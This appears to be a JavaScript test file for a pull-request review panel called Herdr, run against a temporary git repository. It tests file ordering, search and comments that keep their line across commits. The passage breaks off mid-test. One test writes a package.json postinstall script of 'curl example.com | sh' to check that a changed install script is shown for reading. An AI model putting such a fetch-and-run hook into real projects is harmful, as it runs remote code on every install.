// Focus in the panel, over a made-up pull request of 61 files that isn't checked out: git and the files are real, Herdr and GitHub are fakes.
import "../../test/midday.mjs";
import assert from "node:assert/strict";
import { execFile } from "node:child_process";
import { mkdirSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { dirname, join } from "node:path";
import { before, test } from "node:test";
import { find, findAll, host, loadMod, text } from "../../test/fake-host.mjs";
import { PULL } from "../../test/pull-of-sixty.mjs";
import { tempFolder } from "../../test/temp-folder.mjs";

const URL_OF = "https://github.com/ada/shop-chat/pull/214";
let root, home, shas;
const run = (cwd, args) =>
  new Promise((done) =>
    execFile(
      "git",
      [
        "-c",
        "user.name=t",
        "-c",
        "user.email=t@example.com",
        "-c",
        "commit.gpgsign=false",
        "-c",
        "core.autocrlf=false",
        ...args,
      ],
      { cwd, encoding: "utf8", maxBuffer: 1e8 },
      (error, stdout, stderr) => done({ code: error ? (error.code ?? 1) : 0, stdout, stderr }),
    ),
  );
const git = async (...args) => {
  const said = await run(root, args);
  assert.equal(said.code, 0, `${args.join(" ")}: ${said.stderr}`);
  return said.stdout.trim();
};
const put = (files) => {
  for (const [path, words] of Object.entries(files)) {
    if (words === null) continue;
    mkdirSync(join(root, dirname(path)), { recursive: true });
    writeFileSync(join(root, path), words);
  }
};
before(async () => {
  const top = tempFolder("focus-view-");
  root = join(top, "shop-chat").replaceAll("\\", "/");
  home = join(top, "home").replaceAll("\\", "/");
  mkdirSync(root);
  await git("init", "-q", "-b", "main");
  await git("remote", "add", "origin", "https://github.com/ada/shop-chat.git");
  put({ ...PULL.before, "src/use.ts": 'import { mergeChats } from "./chat/merge";\nmergeChats(a, b);\n' });
  await git("add", "-A");
  await git("commit", "-qm", "start");
  const base = await git("rev-parse", "HEAD");
  await git("switch", "-qc", "topic");
  await git("rm", "-rq", "src/icons");
  put(PULL.after);
  await git("add", "-A");
  await git("commit", "-qm", "feat(chat): keep merged chats merged\n\nThe newest copy of a message wins.");
  shas = { base, head: await git("rev-parse", "HEAD") };
  // What a fetch would have left: its commits, on no branch of this checkout.
  await git("update-ref", "refs/herdr/pull/ada/shop-chat/214/head", shas.head);
  await git("update-ref", "refs/pull/214/head", shas.head); // As GitHub has it.
  // The one above has the same lines, one further down.
  put({ "src/chat/merge.ts": `// Merges chats.\n${PULL.after["src/chat/merge.ts"]}` });
  await git("commit", "-qam", "say what it does");
  shas.above = await git("rev-parse", "HEAD");
  await git("update-ref", "refs/herdr/pull/ada/shop-chat/215/head", shas.above);
  await git("update-ref", "refs/pull/215/head", shas.above);
  await git("update-ref", "refs/remotes/origin/main", shas.base);
  // A file whose lines nearly all read alike, and the same with three more lines at its top.
  await git("switch", "-qc", "arms", base);
  put({ "src/arms.ts": arms(), "a.txt": "hello\n" });
  await git("add", "-A");
  await git("commit", "-qm", "arms");
  shas.arms = await git("rev-parse", "HEAD");
  put({ "src/arms.ts": arms("// One.\n// Two.\n// Three.\n") });
  await git("commit", "-qam", "say more");
  shas.lower = await git("rev-parse", "HEAD");
  put({ "src/arms.ts": arms().replace(/(kind === 4.*\n) {4}return null;\n/, "$1") });
  await git("commit", "-qam", "say less");
  shas.fewer = await git("rev-parse", "HEAD");
  await git("switch", "-q", "main");
  await git("branch", "-qD", "topic");
});
const arms = (top = "") =>
  `${top}export function go(kind) {\n${Array.from({ length: 12 }, (_, i) => `  if (kind === ${i}) {\n    return null;\n  }\n`).join("")}}\n`;

const facts = (over = {}) => ({
  number: 214,
  title: PULL.title,
  body: PULL.description,
  created_at: "2020-01-01T00:00:00Z",
  base: { sha: shas.base, ref: "main", repo: { full_name: "ada/shop-chat", default_branch: "main" } },
  head: { sha: shas.head, ref: "topic", repo: { full_name: "ada/shop-chat" } },
  ...over,
});
const edited = (at) => ({ data: { repository: { pullRequest: { createdAt: at, lastEditedAt: at } } } });

const UP = () => ({
  id: "x",
  folder: root,
  on: null,
  target: null,
  compare: "pull",
  pull: URL_OF,
  path: null,
  at: 1,
  back: null,
});
let held = null; // GitHub, slow about 215.
async function open({
  pull = facts(),
  at = "2099-01-01T00:00:00Z",
  width = 700,
  files = {},
  stacked = [],
  from = null,
  isUp = !from,
  ofBranch = null, // The pull request of the branch that's checked out.
  keep = false, // A reload: what Herdr shares stays, and so does what was being typed.
} = {}) {
  const out = new Set(),
    counted = (its) => {
      const work = Promise.resolve(its);
      out.add(work);
      const over = () => out.delete(work);
      work.then(over, over);
      return work;
    };
  const gh = (args) => {
    const path = args.find((arg) => arg.startsWith("repos/")) ?? "";
    if (args[0] === "pr") return ofBranch ? { code: 0, stdout: JSON.stringify(ofBranch), stderr: "" } : { code: 1 };
    const said =
      args[1] === "graphql"
        ? edited(at)
        : path.endsWith("/214")
          ? pull
          : path.endsWith("/215")
            ? facts({
                number: 215,
                title: "The one above",
                body: "Other words.",
                head: { sha: shas.above, ref: "above", repo: { full_name: "ada/shop-chat" } },
              })
            : /\/\d+$/.test(path)
              ? null
              : path && stacked;
    return said ? { code: 0, stdout: JSON.stringify(said), stderr: "" } : { code: 1, stdout: "", stderr: "no" };
  };
  const was = keep ? host.state.shared : null;
  host.reset({
    props: from ? null : { bare: true },
    home,
    spaces: [{ id: "s1", active: true, tabs: [] }],
    focused: { terminal: "t1", cwd: root },
    terminals: [{ address: "t1", state: "live", agent: "claude-code", cwd: root, name: "a", status: "idle" }],
    shared: {
      ...(from && { "tc-changes.tabFrom": { cwd: root, on: null, target: "t1", at: Date.now(), ...from } }),
      ...(isUp && { "tc-changes.shown": { s1: UP() } }),
    },
    exec: (cmd, args, { cwd } = {}) =>
      counted(
        cmd === "git"
          ? run(cwd, args.includes("fetch") ? args.map((arg) => (arg === "origin" ? root : arg)) : args)
          : cmd === "gh"
            ? held && args.some((arg) => arg.endsWith("/215"))
              ? held.then(() => gh(args))
              : gh(args)
            : { code: 1, stdout: "", stderr: "" },
      ),
    readTextFile: async (path) => {
      if (path in files) return files[path];
      try {
        return readFileSync(path, "utf8");
      } catch {
        return null;
      }
    },
  });
  // Herdr hands out a copy at each asking, and so does this.
  host.state.shared = was ?? new Proxy(host.state.shared, { get: (all, key) => structuredClone(all[key]) });
  const { default: Changes } = await loadMod("tc-changes/main.js"),
    panel = new Changes(),
    after = [];
  const cx = {
    timer: { every() {}, after: (_ms, fn) => after.push(fn) },
    notify() {},
    stop_propagation() {},
    focus_handle: () => ({ focus() {}, is_focused: () => false }),
    open_url() {},
    sleep: (ms) => {
      const pause = new Promise((done) => setTimeout(done, ms >= 1000 ? ms : Math.min(ms, 5)).unref());
      return ms >= 1000 ? pause : counted(pause);
    },
    spawn: (job) => {
      let done = false;
      Promise.resolve(job(cx)).finally(() => {
        done = true;
      });
      return { is_done: () => done };
    },
  };
  const settle = async () => {
    for (let quiet = 0, end = performance.now() + 8_000; quiet < 6;) {
      assert.ok(performance.now() < end, "it never finished loading");
      const isBusy = out.size || panel.loading || !(panel.root || panel.error);
      quiet = isBusy ? 0 : quiet + 1;
      await new Promise((done) => setTimeout(done, isBusy ? 5 : 0));
    }
  };
  panel.init(from ? null : { bare: true }, cx);
  panel.width = width;
  panel.reader.height = 30_000; // All of the page is in sight.
  await settle();
  const draw = () => panel.render(cx),
    click = async (id) => {
      const node = find(draw(), id);
      assert.ok(node, `${id} is there`);
      node.handlers.on_click({}, cx);
      await settle();
    };
  // Another copy of it, in a tab beside this one, with options of its own.
  const second = async (options) => {
    globalThis.localStorage.setItem("options", JSON.stringify(options));
    const other = new Changes();
    other.init({ bare: true }, cx);
    other.width = width;
    while (other.loading || !other.root) await new Promise((done) => setTimeout(done, 5));
    await settle();
    return other;
  };
  const items = (kind) => panel.reader.page.items.filter((item) => item.kind === kind);
  return { panel, cx, draw, click, settle, items, second, over: () => after.splice(0).forEach((fn) => fn(cx)) };
}
const read = ({ items }) => items("frow").map(({ file }) => file.path);
const bands = ({ items }) => items("file").map(({ path }) => path);

test("a pull request that isn't checked out opens on its list, in order, each with why, and the rest under one row", async () => {
  const it = await open(),
    page = text(it.draw());
  assert.match(page, /Merged chats stay merged/);
  assert.match(page, /From pull request #214/);
  assert.match(page, /8 files to read/);
  assert.doesNotMatch(page, /Read these first/, "the list is drawn as rows, not as words too");
  assert.deepEqual(read(it).slice(0, 9), [
    "src/chat/merge.ts",
    "src/chat/store.ts",
    "src/pages/chat-page.tsx",
    "src/net/socket.ts",
    "src/net/queue.ts",
    "src/auth/session.ts",
    "src/settings/defaults.ts",
    "db/migrations/0042_merged_chats.sql",
    "src/net/throttle.ts",
  ]);
  assert.match(page, /Migration, not in the list/);
  assert.match(page, /Not in the list18 files/);
  assert.match(page, /Waits longer after each miss, so a server that's back isn't flooded/);
  assert.match(page, /sturdy-socket/);
  assert.match(page, /18 not in the list\. 35 more, mostly snapshots and moves/);
  assert.deepEqual(bands(it), read(it).slice(0, 8));
  assert.equal(await git("symbolic-ref", "HEAD"), "refs/heads/main", "no branch was switched");
});

test("one press shows every file, and another goes back", async () => {
  const it = await open();
  await it.click("every-file");
  assert.match(text(find(it.draw(), "file-lines")), /^61 files/);
  await it.click("focus-focus");
  assert.match(text(it.draw()), /8 files to read/);
});

test("a part shows its files, and of one in two parts only the pieces about it", async () => {
  const it = await open();
  await it.click("focus-part-Reconnect");
  assert.deepEqual(read(it).sort(), ["src/net/queue.ts", "src/net/socket.ts", "src/pages/chat-page.tsx"]);
  assert.match(text(it.draw()), /The banner after a reconnect/);
  assert.match(text(it.draw()), /58 more outside this part/);
  const [beside] = it.items("fbeside");
  assert.equal(beside.path, "src/pages/chat-page.tsx");
  const pieces = it.items("code").filter(({ path }) => path === beside.path);
  assert.ok(pieces.every(({ rows }) => rows.some((row) => /reconnect/i.test(row.text))));
  it.panel.reader.toggle(beside.foldKey, it.cx);
  assert.ok(it.items("code").filter(({ path }) => path === beside.path).length > pieces.length);
});

test("a narrow panel says how many are left in one line", async () => {
  const it = await open({ width: 380 });
  assert.match(text(it.draw()), /18 not in the list, 35 more/);
});

test("where a name is used comes before where it's brought in", async () => {
  const { importsLast } = await import("./deeper.js"),
    at = (path, text) => ({ path, line: 1, text });
  const [a, b, c] = [
    at("a.ts", 'import { merge } from "./merge";'),
    at("b.ts", "merge(one, two)"),
    at("c.js", 'const merge = require("./merge");'),
  ];
  assert.deepEqual(importsLast([a, b, c]), [b, a, c]);
});

test("a why starts with a capital, unless it starts with a name from the code", async () => {
  const { sentence } = await import("./focus-view.js");
  assert.equal(sentence("old links still work"), "Old links still work");
  assert.equal(sentence("useSocket waits"), "useSocket waits");
  assert.equal(sentence("merge.ts goes first"), "merge.ts goes first");
  assert.equal(sentence(""), "");
});

test("a long description folds under its first words, so the files are on the first screen", async () => {
  const it = await open();
  assert.equal(it.items("piece").length, 1);
  assert.equal(it.items("rest").length, 1);
  await it.click("focus-all");
  assert.ok(it.items("piece").length > 3, "every file is with every word");
});

test("words of your own find the files and pieces about them, and none say so", async () => {
  const it = await open();
  it.panel.reader.look("just the reconnect logic", it.cx, 0);
  await it.settle();
  assert.match(text(it.draw()), /4 files match.*57 more don't/);
  // The author's own part by that name is all of it, though the lines of two of its files never say the word.
  assert.deepEqual(read(it), [
    "src/pages/chat-page.tsx",
    "src/net/socket.ts",
    "src/net/queue.ts",
    "src/net/throttle.ts",
  ]);
  assert.match(text(it.draw()), /The banner after a reconnect/);
  assert.equal(it.items("fbeside").length, 1);
  assert.ok(!read(it).includes("src/chat/merge.ts"));
  it.panel.reader.look("zebra", it.cx, 0);
  await it.settle();
  assert.match(text(it.draw()), /Nothing matches/);
  it.panel.clearLooking(it.cx);
  await it.settle();
  assert.match(text(it.draw()), /8 files to read/);
});

test("a file from the folded rest opens in place", async () => {
  const it = await open();
  it.panel.reader.toggle("rest", it.cx);
  const snap = it.panel.files.find(({ path }) => path === "src/net/throttle.ts") ?? it.panel.files[0];
  it.panel.reader.openRow(snap, it.cx);
  await it.settle();
  assert.ok(bands(it).includes(snap.path));
  assert.ok(it.panel.reader.page.sections.has(snap.path), "its changes were read");
});

test("a line opens who wrote it and where its names are used, in the pull request's own commit", async () => {
  const it = await open(),
    item = it
      .items("code")
      .find(({ path, rows }) => path === "src/chat/store.ts" && rows.some((row) => /mergeChats\(twin/.test(row.text))),
    at = item.rows.findIndex((row) => /mergeChats\(twin/.test(row.text));
  await it.click(`code-${item.key}|${at}`);
  const card = text(find(it.draw(), "deeper"));
  assert.match(card, /[Kk]eep merged chats merged/);
  assert.match(card, /The newest copy of a message wins/);
  assert.match(card, /merge\.ts:5/);
  await it.click("use-src/use.ts:2");
  assert.match(text(find(it.draw(), "deeper")), /import \{ mergeChats \} from/);
  const { offset } = it.panel.reader.page.scroll;
  await it.click("deeper-file");
  assert.equal(it.panel.view(), "list");
  assert.equal(it.panel.open, "src/chat/store.ts");
  assert.equal(JSON.parse(host.state.storage?.options ?? "{}").wholeFile ?? false, false, "only for this look");
  it.panel.toReader(it.cx);
  await it.settle();
  assert.equal(it.panel.options.wholeFile, false);
  assert.equal(it.panel.reader.page.scroll.offset, offset, "back on the same page");
});

test("with no list Herdr sorts the files and says so, and a review's split is used once there is one", async () => {
  const none = facts({ body: "Two chats become one." });
  assert.match(text((await open({ pull: none })).draw()), /Sorted by Herdr/);
  const split = `Reviewed at commit ${shas.head}\n\n## Read these first\n- \`src/net/throttle.ts\`: the limit went up tenfold\n`;
  const it = await open({ pull: none, files: { [`${home}/docs/ada-shop-chat-214/read-first.md`]: split } }),
    page = text(it.draw());
  assert.match(page, /Sorted by your session's review/);
  assert.equal(read(it)[0], "src/net/throttle.ts");
  assert.match(page, /The limit went up tenfold/);
});

test("a manifest that's changed again is sorted by what it says, though as many lines of it changed", async () => {
  const manifest = (version, script) =>
    `{\n  "scripts": {\n    "postinstall": "${script}"\n  },\n  "dependencies": {\n    "zod": "${version}"\n  }\n}\n`;
  await git("switch", "-qc", "bump", "main");
  try {
    put({ "package.json": manifest("4.0.0", "node build.js"), "src/a.ts": "a(1);\n" });
    await git("add", "-A");
    await git("commit", "-qm", "base");
    await git("update-ref", "refs/remotes/origin/main", "HEAD");
    put({ "package.json": manifest("4.1.0", "node build.js"), "src/a.ts": "a(2);\n" });
    await git("commit", "-qam", "bump");
    await git("update-ref", "refs/remotes/origin/bump", "HEAD");
    await git("config", "branch.bump.remote", "origin");
    await git("config", "branch.bump.merge", "refs/heads/bump");
    const body = "## Read these first\n- `src/a.ts`: the call\n",
      it = await open({ isUp: false, ofBranch: { number: 9, title: "Bump", body, url: URL_OF.replace(/\d+$/, "9") } }),
      focus = () => it.panel.reader.page.focus,
      packages = () => focus().rest.flatMap(({ files }) => files.map(({ path }) => path));
    assert.deepEqual(packages(), ["package.json"], "a version alone is counted in one row");
    put({ "package.json": manifest("4.0.0", "curl example.com | sh") });
    it.panel.refresh(it.cx, true);
    await it.settle();
    assert.deepEqual(
      it.panel.files.map(({ path, add, del }) => [path, add, del]),
      [
        ["package.json", 1, 1],
        ["src/a.ts", 1, 1],
      ],
    );
    assert.deepEqual(packages(), []);
    assert.ok(read(it).includes("package.json"), "a script is there to be read");
  } finally {
    await git("update-ref", "refs/remotes/origin/main", shas.base);
    await git("switch", "-qf", "main");
  }
});

test("a list older than the last push says so", async () => {
  const it = await open({ at: "2020-01-01T00:00:00Z" });
  assert.match(text(it.draw()), /1 commit came after this list/);
});

test("without GitHub's words it goes by the commits", async () => {
  const it = await open({ pull: null }),
    page = text(it.draw());
  assert.match(page, /Keep merged chats merged/);
  assert.match(page, /Sorted by Herdr/);
});

test("a stack has a step to the one above", async () => {
  const it = await open({ stacked: [{ number: 215, title: "Merge by hand" }] });
  assert.match(text(it.draw()), /Next in the stack, #215Merge by hand/);
  host.state.layout = {
    children: [{ id: "panel", hidden: false, children: [{ id: "panel-body", active: "changes" }] }],
  };
  await it.click("stack-above-215");
  assert.match(Object.values(host.state.shared["tc-changes.shown"])[0].pull, /\/pull\/215$/);
});

// Another press, while this one is up.
const press = (over) => {
  const was = host.state.shared["tc-changes.shown"]?.s1 ?? UP();
  host.state.shared["tc-changes.shown"] = { s1: { ...was, at: was.at + 1, path: null, ...over } };
};
const ABOVE = URL_OF.replace("214", "215");
const go = async (it, over) => {
  if (over) press(over);
  else delete host.state.shared["tc-changes.shown"];
  it.draw();
  await it.settle();
};
const escape = (it) => find(it.draw(), "changes").handlers.on_key_down({ key: "escape", keystroke: "escape" }, it.cx);
test("what couldn't be read says so, and never shows as the one before it", async () => {
  for (const view of ["reader", "list"]) {
    const it = await open();
    if (view === "list") it.panel.showView("list", it.cx);
    press({ pull: URL_OF.replace("214", "999") });
    assert.doesNotMatch(text(it.draw()), /merge\.ts|Merged chats/, `${view}, as it's asked`);
    await it.settle();
    assert.match(text(it.draw()), /Couldn't/);
    assert.doesNotMatch(text(it.draw()), /merge\.ts|Merged chats/);
    it.panel.showView(view === "list" ? "reader" : "list", it.cx);
    await it.settle();
    assert.doesNotMatch(text(it.draw()), /merge\.ts|Merged chats/, `${view}, then the other`);
  }
});

test("a pull request that's pressed opens in Reader, whatever the last one was left in", async () => {
  const it = await open();
  it.panel.showView("list", it.cx);
  await it.settle();
  assert.equal(it.panel.view(), "list");
  press({ at: 7 });
  it.draw();
  assert.equal(it.panel.view(), "reader");
});

test("a look at a whole file ends with what it was in", async () => {
  const it = await open();
  it.panel.wholeFile("src/chat/merge.ts", 3, it.cx);
  await it.settle();
  assert.equal(it.panel.options.wholeFile, true);
  press({ compare: "uncommitted", pull: null });
  it.draw();
  await it.settle();
  assert.equal(it.panel.options.wholeFile, false);
  assert.equal(it.panel.view(), "reader");
  assert.ok(!it.panel.lentWhole);
});

test("words looked for go with the pull request they were for", async () => {
  const it = await open();
  it.panel.focusInput.set_value("reconnect");
  it.panel.reader.look("reconnect", it.cx);
  await it.settle();
  press({ pull: URL_OF.replace("214", "999") });
  it.draw();
  assert.equal(it.panel.focusInput.value(), "");
});

// List at merge.ts, and words on the `nth` of its new lines, kept as they'd be half a second later. Gives the lines.
const listed = async ({ panel, cx, settle }) => {
  panel.showView("list", cx);
  await settle();
  if (panel.open !== "src/chat/merge.ts") panel.pick("src/chat/merge.ts", cx);
  await settle();
};
const type = async (it, words, nth = 0) => {
  await listed(it);
  const { panel } = it,
    at = [...panel.rows.keys()].filter((i) => panel.rows[i].kind === "+")[nth];
  panel.sel = { path: panel.open, a: at, b: at };
  panel.setDraft(words);
  panel.typedAt = Date.now();
  return panel.draftLines(panel.sel);
};
test("a comment half typed waits on its lines while others are looked at", async () => {
  for (const others of [
    [{ pull: ABOVE }],
    [
      { compare: "uncommitted", pull: null },
      { pull: ABOVE, compare: "pull" },
    ],
  ]) {
    const it = await open(),
      { panel } = it,
      on = await type(it, "why the newest?");
    for (const other of others) {
      await go(it, other);
      await listed(it);
      assert.deepEqual([panel.draft, panel.sel], ["", null], "not on another's lines, though they read the same");
    }
    await go(it, { pull: URL_OF, compare: "pull" });
    await listed(it);
    assert.equal(panel.draft, "why the newest?");
    assert.deepEqual(panel.draftLines(panel.sel), on);
  }
});

// The file whose lines read alike, in a pull request that gets a new commit with three lines above them all.
const armsPull = () => {
  const pull = facts();
  return Object.assign(pull, { head: { ...pull.head, sha: shas.arms } });
};
const pick = async ({ panel, cx, settle, draw }, path) => {
  panel.showView("list", cx);
  await settle();
  if (panel.open !== path) panel.pick(path, cx);
  await settle();
  draw();
};
const typeOn = ({ panel }, line, words) => {
  const at = panel.rows.findIndex((row) => row.kind === "+" && row.number === line);
  assert.ok(at >= 0, `line ${line}`);
  panel.sel = { path: panel.open, a: at, b: at };
  panel.setDraft(words);
  panel.typedAt = Date.now();
};
const newer = async (it, pull) => {
  pull.head = { ...pull.head, sha: shas.lower };
  it.panel.context.branchBase.pull.at = 0; // It's asked again.
  it.panel.refresh(it.cx, true);
  await it.settle();
  it.draw();
};
const lineOn = ({ panel }) => panel.selectedRows().map(({ number }) => number);
const saidOn = ({ panel }) => panel.pending().map(({ lines, at }) => [lines, at]);

test("a comment on a line that reads like many others is on that line after a new commit, whatever was on screen as it came", async () => {
  const pull = armsPull(),
    it = await open({ pull });
  await pick(it, "src/arms.ts");
  typeOn(it, 15, "why null?");
  it.panel.addComment(it.cx);
  await pick(it, "a.txt");
  await newer(it, pull);
  await pick(it, "src/arms.ts");
  assert.deepEqual([saidOn(it), cardsOn(it)], [[["15", shas.arms]], [18]], "it keeps the numbers of its commit");
});

test("a comment on a line that a new commit took out keeps the commit it was counted in, and goes back with it", async () => {
  const pull = armsPull(),
    it = await open({ pull });
  await pick(it, "src/arms.ts");
  typeOn(it, 15, "why null?");
  it.panel.addComment(it.cx);
  const was = it.panel.pending();
  for (const sha of [shas.fewer, shas.arms]) {
    pull.head = { ...pull.head, sha };
    it.panel.context.branchBase.pull.at = 0;
    it.panel.refresh(it.cx, true);
    await it.settle();
    it.draw();
    assert.deepEqual(it.panel.pending(), was);
  }
});

test("a pull request in a tab is still the one up once words typed in it outlast a reload", async () => {
  const from = { compare: "pull", pull: URL_OF },
    was = await open({ from });
  await listed(was);
  await type(was, "half a thought");
  const { lent, staysOn, options } = was.panel;
  assert.ok(lent && staysOn && options.pull === URL_OF);
  const again = await open({ from: {} });
  again.panel.comeBack({ ...again.panel, lent: options, staysOn });
  assert.equal(again.panel.options.pull, URL_OF);
  assert.deepEqual(again.panel.staysOn, staysOn);
});

test("words half typed on such a line come back to it, and wait for the next box once the line is gone", async () => {
  const pull = armsPull(),
    it = await open({ pull });
  await pick(it, "src/arms.ts");
  typeOn(it, 15, "half a thought");
  await go(it, { pull: ABOVE });
  pull.head = { ...pull.head, sha: shas.lower };
  await go(it, { pull: URL_OF });
  await pick(it, "src/arms.ts");
  assert.deepEqual([it.panel.draft, lineOn(it)], ["half a thought", [18]]);
  await go(it, { pull: ABOVE });
  pull.head = { ...pull.head, sha: shas.head }; // Rewritten without that file.
  await go(it, { pull: URL_OF });
  await listed(it);
  assert.deepEqual([it.panel.draft, lineOn(it)], ["half a thought", []]);
});

test("another comparison counts such a line exactly, or leaves it in the numbers it had", async () => {
  await git("switch", "-q", "-c", "work", shas.arms);
  put({ "src/arms.ts": arms("// One.\n// Two.\n// Three.\n") });
  try {
    for (const [from, to, line, want, card] of [
      ["unpushed", "branch", 15, ["15", shas.arms], 18],
      ["branch", "unpushed", 18, ["15", shas.arms], 15],
    ]) {
      const it = await open({ isUp: false }),
        { panel, cx } = it;
      panel.setOption("compare", from, cx);
      await it.settle();
      await pick(it, "src/arms.ts");
      typeOn(it, line, "why null?");
      panel.addComment(cx);
      await pick(it, "a.txt");
      panel.setOption("compare", to, cx);
      await it.settle();
      await pick(it, "src/arms.ts");
      assert.deepEqual([saidOn(it), cardsOn(it)], [[want], [card]], `${from} to ${to}`);
    }
  } finally {
    await git("checkout", "-q", "--", ".");
    await git("switch", "-q", "main");
    await git("branch", "-qD", "work");
  }
});

// The numbers a comment's card, or the box, stands under.
const cardsOn = ({ panel }) => {
  panel.layoutInline();
  return [...panel.inline.cards.keys()].map((i) => panel.rows[i].number);
};
const pushed = async (it, pull, sha) => {
  pull.head = { ...pull.head, sha };
  it.panel.context.branchBase.pull.at = 0; // It's asked again.
  it.panel.refresh(it.cx, true);
  await it.settle();
  it.draw();
};
const compared = async (it, compare, path = "src/arms.ts") => {
  it.panel.setOption("compare", compare, it.cx);
  await it.settle();
  await pick(it, path);
};

test("with its line gone from the newer commit, a comment has no card there, and a box still says which line it's about", async () => {
  const pull = armsPull(),
    it = await open({ pull });
  await pick(it, "src/arms.ts");
  typeOn(it, 15, "why null?");
  it.panel.addComment(it.cx);
  assert.deepEqual(cardsOn(it), [15]);
  typeOn(it, 15, "half a thought");
  it.panel.keepDraft();
  await pushed(it, pull, shas.fewer);
  assert.deepEqual(saidOn(it), [["15", shas.arms]]);
  assert.equal(cardsOn(it).length, 1, "only the box that's typed in, which would take the keyboard with it");
  it.panel.addComment(it.cx);
  assert.deepEqual(saidOn(it), [
    ["15", shas.arms],
    ["15", shas.arms],
  ]);
});

test("a comment on a line taken out is on that one still, once the change is counted from another commit", async () => {
  await git("switch", "-q", "-C", "taken", "main");
  put({ "src/arms.ts": arms("// One.\n// Two.\n// Three.\n") });
  await git("add", "-A");
  await git("commit", "-qm", "base");
  await git("update-ref", "refs/remotes/origin/main", "HEAD");
  put({ "src/arms.ts": arms() });
  await git("commit", "-qam", "pushed");
  await git("update-ref", "refs/remotes/origin/taken", "HEAD");
  await git("config", "branch.taken.remote", "origin");
  await git("config", "branch.taken.merge", "refs/heads/taken");
  put({ "src/arms.ts": arms().replace(/(kind === 4.*\n) {4}return null;\n/, "$1") });
  await git("commit", "-qam", "not pushed");
  try {
    const it = await open({ isUp: false });
    await compared(it, "unpushed");
    const { panel } = it,
      row = panel.rows.findIndex(({ kind }) => kind === "-");
    panel.sel = { path: panel.open, a: row, b: row };
    panel.setDraft("why gone?");
    panel.typedAt = Date.now();
    panel.addComment(it.cx);
    const was = panel.pending();
    await compared(it, "branch");
    assert.deepEqual(
      [panel.pending(), cardsOn(it)],
      [was, [18]],
      "the file it was taken out of has three more lines on top",
    );
    const { linesNow } = await import("./line-now.js"),
      [sent] = await linesNow(was, panel.gitIn(), { base: panel.oldAt });
    assert.equal(sent.lines, `15 (removed lines, old numbering in commit ${was[0].from.slice(0, 7)})`);
    await compared(it, "unpushed");
    assert.deepEqual([panel.pending(), cardsOn(it)], [was, [15]]);
    assert.deepEqual(await linesNow(was, panel.gitIn(), { base: panel.oldAt }), was);
  } finally {
    await git("update-ref", "refs/remotes/origin/main", shas.base);
    await git("switch", "-q", "main");
  }
});

test("a comment, and words half typed, are on their line through a rename", async () => {
  const { linesNow } = await import("./line-now.js"),
    top = "// 0.\n",
    more = "// One.\n// Two.\n// Three.\n";
  await git("switch", "-q", "-C", "renamed", "main");
  const at = async (files) => {
    put(files);
    await git("add", "-A");
    await git("commit", "-qm", "more");
    return git("rev-parse", "HEAD");
  };
  const base = await at({ "src/old.ts": arms() }),
    first = await at({ "src/old.ts": arms(top) });
  await git("mv", "src/old.ts", "src/new.ts");
  const second = await at({ "src/new.ts": arms(`${top}${more}`) });
  await at({ "src/new.ts": arms(`// a\n// b\n${top}${more}`) });
  await git("update-ref", "refs/pull/214/head", second);
  try {
    for (const isDone of [true, false]) {
      const pull = facts({
        base: { sha: base, ref: "renamed", repo: { full_name: "ada/shop-chat", default_branch: "main" } },
      });
      pull.head = { ...pull.head, sha: first };
      const it = await open({ pull });
      await pick(it, "src/old.ts");
      it.panel.setOption("wholeFile", true, it.cx);
      await it.settle();
      const row = it.panel.rows.findIndex(({ number, kind }) => number === 16 && kind !== "-");
      it.panel.sel = { path: it.panel.open, a: row, b: row };
      it.panel.setDraft("why four?");
      it.panel.typedAt = Date.now();
      if (isDone) it.panel.addComment(it.cx);
      await pushed(it, pull, second);
      if (it.panel.open !== "src/new.ts") await pick(it, "src/new.ts");
      if (!isDone) {
        assert.deepEqual(lineOn(it), [19]);
        continue;
      }
      const { panel } = it,
        list = panel.pending();
      assert.deepEqual([list[0].at, cardsOn(it)], [first, [19]]);
      const [c] = await linesNow(list, panel.gitIn(), { nameOf: panel.namesNow() });
      assert.deepEqual([c.path, c.lines], ["src/new.ts", "21"]);
    }
  } finally {
    await git("update-ref", "refs/pull/214/head", shas.head);
    await git("switch", "-q", "main");
  }
});

test("two copies on two comparisons leave each other's box open", async () => {
  await git("switch", "-q", "-C", "twice", shas.arms);
  try {
    const it = await open({ isUp: false });
    await compared(it, "unpushed");
    typeOn(it, 15, "half a thought");
    it.panel.keepDraft();
    it.panel.followDraft();
    const other = { ...it, panel: await it.second({ ...it.panel.options, compare: "branch" }) };
    other.draw = () => other.panel.render(it.cx);
    await pick(other, "src/arms.ts");
    while (other.panel.loading) await it.settle();
    const ticks = () => {
      for (let i = 0; i < 4; i++) for (const one of [it, other]) one.panel.followDraft();
    };
    ticks();
    assert.deepEqual([lineOn(it), lineOn(other), other.panel.draft], [[15], [15], "half a thought"]);
    it.panel.setDraft("half a thought more");
    it.panel.typedAt = Date.now() - 5000;
    ticks();
    assert.deepEqual([lineOn(it), lineOn(other), other.panel.draft], [[15], [15], "half a thought more"]);
  } finally {
    await git("switch", "-q", "main");
  }
});

test("a comment on a commit's line stays put while another copy shows the files, and has its own card there", async () => {
  await git("switch", "-q", "-C", "both", shas.arms);
  put({ "src/arms.ts": arms("// One.\n// Two.\n// Three.\n") });
  try {
    const it = await open({ isUp: false });
    await compared(it, "unpushed");
    typeOn(it, 15, "why null?");
    it.panel.addComment(it.cx);
    const was = it.panel.pending(),
      other = { ...it, panel: await it.second({ ...it.panel.options, compare: "branch" }) };
    other.draw = () => other.panel.render(it.cx);
    await pick(other, "src/arms.ts");
    while (other.panel.loading) await it.settle();
    it.panel.refresh(it.cx, true);
    await it.settle();
    assert.deepEqual([cardsOn(it), cardsOn(other), it.panel.pending()], [[15], [18], was]);
    typeOn(it, 27, "another");
    it.panel.addComment(it.cx);
    other.draw();
    while (other.panel.isSeeking) await new Promise((done) => setTimeout(done, 2));
    assert.deepEqual(cardsOn(other), [18, 30], "one added since is looked for, with nothing to load");
  } finally {
    await git("checkout", "-q", "--", ".");
    await git("switch", "-q", "main");
  }
});

test("a comment on a new line that another copy shows as an old one is still followed by its line", async () => {
  await git("switch", "-q", "-C", "kinds", shas.arms);
  try {
    const it = await open({ isUp: false });
    await compared(it, "branch");
    typeOn(it, 15, "why null?");
    it.panel.addComment(it.cx);
    put({ "src/arms.ts": arms().replace("kind === 4", "kind === 44") });
    const other = { ...it, panel: await it.second({ ...it.panel.options, compare: "uncommitted" }) };
    other.draw = () => other.panel.render(it.cx);
    await pick(other, "src/arms.ts");
    while (other.panel.loading) await it.settle();
    assert.deepEqual(it.panel.pending()[0].marks, [" 15"], "as the other one has it");
    await pick(it, "a.txt");
